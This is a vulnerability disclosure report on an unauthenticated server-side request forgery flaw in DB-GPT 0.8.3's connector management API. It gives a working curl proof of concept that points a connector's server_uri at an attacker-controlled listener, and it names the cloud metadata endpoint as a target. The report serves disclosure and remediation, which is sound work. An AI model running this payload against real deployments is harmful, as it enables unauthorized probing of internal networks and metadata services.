# Server-Side Request Forgery (SSRF) in Connector Activation — server_uri Parameter
Security Assessment Report Target: DB-GPT 0.8.3 — Connector Management API

## Affected Product
Product: DB-GPT
Version tested: 0.8.3
Image: eosphorosai/dbgpt-openai:v0.8.3
Affected component: Connector Management (Serve) — custom MCP connector activation
Relevant endpoints: POST /api/v2/serve/connectors/ and POST /api/v2/serve/connectors/{id}/test
Vulnerable parameter: config.server_uri (JSON body)
Vulnerable source files: packages/dbgpt-serve/src/dbgpt_serve/connector/api/endpoints.py, packages/dbgpt-core/src/dbgpt/agent/resource/connector/manager.py
Vendor: https://github.com/eosphoros-ai/DB-GPT

## 1. Summary
A Server-Side Request Forgery vulnerability was identified in the connector activation flow of DB-GPT 0.8.3.

When a `custom_mcp` connector is created, the user-supplied `config.server_uri` is used to activate the connector, which opens a network connection (MCP/HTTP handshake) to that URI. The same handshake can be triggered on demand through the connector `test` route. Neither route requires authentication, and the destination URL is not validated against internal ranges, localhost, or cloud metadata endpoints.

Exploitation was confirmed by creating a connector whose `server_uri` pointed at an attacker-controlled listener and observing the inbound request originating from the DB-GPT server, with no `Authorization` header present.

## 2. Vulnerability Classification
| Field | Details |
|---|---|
| Exploitation Method | Server-Side Request Forgery (SSRF) |
| CWE | CWE-918 (Server-Side Request Forgery) |
| Severity | High |
| CVSS v3.1 | 8.6 — CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N |
| Authentication | Not required — anonymous attacker |

## 3. Source Code Location
File: packages/dbgpt-serve/src/dbgpt_serve/connector/api/endpoints.py

The create and test routes are reachable without the `check_api_key` dependency:

```python
@router.post("/")                        # create_connector  — no check_api_key
async def create_connector(request: ConnectorCreateRequest, service=Depends(get_service)):
    return Result.succ(await blocking_func_to_async(global_system_app, service.create_connector, request))

@router.post("/{connector_id}/test")     # test_connector    — no check_api_key
async def test_connector(connector_id: str, service=Depends(get_service)):
    return Result.succ(await service.test_connection(connector_id))
```

File: packages/dbgpt-core/src/dbgpt/agent/resource/connector/manager.py

The user-supplied `server_uri` is taken from the connector config and passed to the MCP client, which performs the outbound handshake. No destination validation is applied:

```python
server_uri = extra_config["server_uri"]
...
pack = MCPToolPack(
    mcp_servers=server_uri,
    default_headers=headers,
    name=pack_name,
    transport=transport,
)
await asyncio.wait_for(
    pack.preload_resource(),      # <-- opens the connection to server_uri
    timeout=_CONNECTOR_PRELOAD_TIMEOUT_S,
)
```

`preload_resource()` (packages/dbgpt-core/src/dbgpt/agent/resource/tool/pack.py) opens the MCP client session and calls `session.initialize()` against `server_uri`.

## 4. Input Validation Analysis
The `server_uri` value flows from the HTTP request body into the MCP client without any allowlist or destination check:

- There is no authentication guard on the create/test routes (see the Broken Access Control finding for the same module).
- There is no validation that `server_uri` points to a permitted host. Internal addresses, `localhost`, private ranges and the cloud metadata address (169.254.169.254) are not blocked.
- The handshake is bounded only by a timeout; the connection attempt is still made to the attacker-chosen destination.

The existing logic therefore does not prevent the server from issuing requests to arbitrary, attacker-controlled destinations.

## 5. Proof of Concept
Attacker-controlled listener (host reachable by the server):

```bash
python3 -m http.server 8000 --bind 0.0.0.0
```

Create a connector pointing at the listener and trigger the handshake, with no Authorization header. Because DB-GPT runs in a container, the destination uses the Docker gateway address of the host (e.g. 172.19.0.1) rather than 127.0.0.1:

```bash
CID=$(curl -s -X POST http://127.0.0.1:5670/api/v2/serve/connectors/ \
  -H 'Content-Type: application/json' \
  -d '{"connector_type":"custom_mcp","display_name":"ssrf","credentials":{"auth_type":"none"},"config":{"server_uri":"http://172.19.0.1:8000/mcp","transport":"streamable_http"}}' \
  | grep -oE '"connector_id":"[^"]+"' | head -1 | cut -d'"' -f4)

curl -s -X POST "http://127.0.0.1:5670/api/v2/serve/connectors/$CID/test"
```

## 6. Dynamic Evidence
Exploitation was validated against a local, isolated instance (eosphorosai/dbgpt-openai:v0.8.3), with no credentials supplied.

The attacker-controlled listener recorded the inbound request originating from the DB-GPT server:

```
172.19.0.3 - - [28/Dec/2026 20:52:04] code 501, message Unsupported method ('POST')
172.19.0.3 - - [28/Dec/2026 20:52:04] "POST /mcp HTTP/1.1" 501 -
```

Here `172.19.0.3` is the DB-GPT server container and `172.19.0.1:8000` is the attacker-controlled host. The 501 is the listener's own response to the POST; the relevant fact is that the request arrived.

| Test | Result |
|---|---|
| Create custom_mcp connector with attacker server_uri (no auth) | HTTP 200 |
| Outbound request observed on attacker listener | POST /mcp from the DB-GPT server |

The combination of source code evidence and the observed inbound request confirms the vulnerability.

## 7. Exploitation Requirements
Exploitation requires:

- Network access to the DB-GPT API (default port 5670).
- The Connector Serve module enabled (default).

No authentication, no user interaction, and no prior privileges are required. The flaw is reachable by an anonymous, unauthenticated user.

## 8. Impact
An unauthenticated attacker can force the DB-GPT server to issue HTTP requests to arbitrary destinations. This can be used to:

- Reach internal services that are not exposed externally.
- Map internal hosts and ports from response/error/timing behavior.
- Access cloud metadata endpoints (e.g. 169.254.169.254) from the server.
- Use the server as a proxy for outbound requests.

Full response bodies depend on the protocol the MCP client expects, but blind SSRF (reachability, timing, error signals) is sufficient for internal reconnaissance. Further impact depends on the internal network reachable from the server.

## 9. Recommendations
- Require authentication on the connector create and test routes.
- Validate `server_uri` before connecting: enforce an allowlist of permitted hosts/schemes, and block localhost, private/link-local ranges and the cloud metadata address.
- Resolve the destination and re-check the resolved IP against the blocklist to prevent DNS-rebinding and redirect-based bypasses.
- Consider routing connector traffic through an egress proxy with explicit destination policy.

## 10. Conclusion
The connector activation flow of DB-GPT 0.8.3 uses an unauthenticated, user-supplied `server_uri` to perform an outbound connection, without validating the destination. This was confirmed through source code review of the route and manager layers and through dynamic testing, where the server issued a request to an attacker-controlled listener.

The observed behavior confirms a Server-Side Request Forgery vulnerability (CWE-918) in the Connector Serve API of DB-GPT 0.8.3.

## Disclosure
Vendor has no private reporting channel (GitHub Private Vulnerability Reporting is disabled and there is no SECURITY.md or security contact). The maintainers were contacted via a public GitHub issue requesting a private channel, without disclosing technical details:

- Vendor contact: https://github.com/eosphoros-ai/DB-GPT/issues/3555
- Date: 2026-12-28
- Status: Awaiting response

CVE assignment and disclosure coordination are being handled through VulDB.

## 11. Credits
Researcher: 11Lnz – Enzo Lenzi
